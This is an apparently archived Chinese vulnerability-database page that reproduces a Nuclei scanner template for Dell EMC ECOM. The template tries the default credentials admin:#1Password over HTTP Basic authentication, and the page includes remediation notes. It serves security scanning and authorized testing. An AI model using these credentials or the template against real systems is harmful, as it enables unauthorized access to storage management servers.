---
title: 'emcecom-default-login: Dell EMC ECOM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dell EMC ECOM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/emcecom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ux5ZuYuFIEmN38vwtjHllJk6tkU5G0ObDlBgqEL-lWvz6vp88qkym9R2jqYpV0Yc_O8qA_j7kFS_OJomDGAMwlvwmSMq
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/emcecom-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1816
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dell-emc-ecom-default-credentials.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.dell.com/support/kbdoc/en-us/000171270
---

# emcecom-default-login: Dell EMC ECOM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ux5ZuYuFIEmN38vwtjHllJk6tkU5G0ObDlBgqEL-lWvz6vp88qkym9R2jqYpV0Yc_O8qA_j7kFS_OJomDGAMwlvwmSMq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dell EMC ECOM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dell EMC ECOM default login information "(admin:#1Password)" was discovered.

## PoC

```yaml
id: emcecom-default-login

info:
  name: Dell EMC ECOM - Default Login
  author: Techryptic (@Tech)
  severity: high
  description: Dell EMC ECOM default login information "(admin:#1Password)" was discovered.
  remediation: To resolve this issue, perform a "remsys" and "addsys" with no other operations occurring (reference the appropriate SMI-S provider documentation) and specify the new password when re-adding the array. If there are issues performing the "addsys" operation, it is recommended to restart the management server on each SP.
  reference:
    - https://www.dell.com/support/kbdoc/en-za/000171270/vipr-controller-operation-denied-by-clariion-array-you-are-not-privileged-to-perform-the-requested-operation
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 1
  tags: dell,emc,ecom,default-login,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/"
    headers:
      Authorization: "Basic {{base64(username + ':' + password)}}"

    payloads:
      username:
        - 'admin'
      password:
        - '#1Password'
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Set-Cookie: ECOMSecurity"
        part: header

      - type: word
        words:
          - "Welcome to ECOM"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100d9f4c4b731778187869b8eaf8f8663b274b3e4a435ac33ab1acf9c9a0b629be9022100e35f8cbd2023f3f924f17ebbf1e699554079919b6bd91f7e97794fef0701637f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_emcecom-default-login-dell-emc-ecom-default-login.yaml`](../../pocs/2025/2025_emcecom-default-login-dell-emc-ecom-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dell/emcecom-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/emcecom-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/1816
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/dell-emc-ecom-default-credentials.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.dell.com/support/kbdoc/en-us/000171270
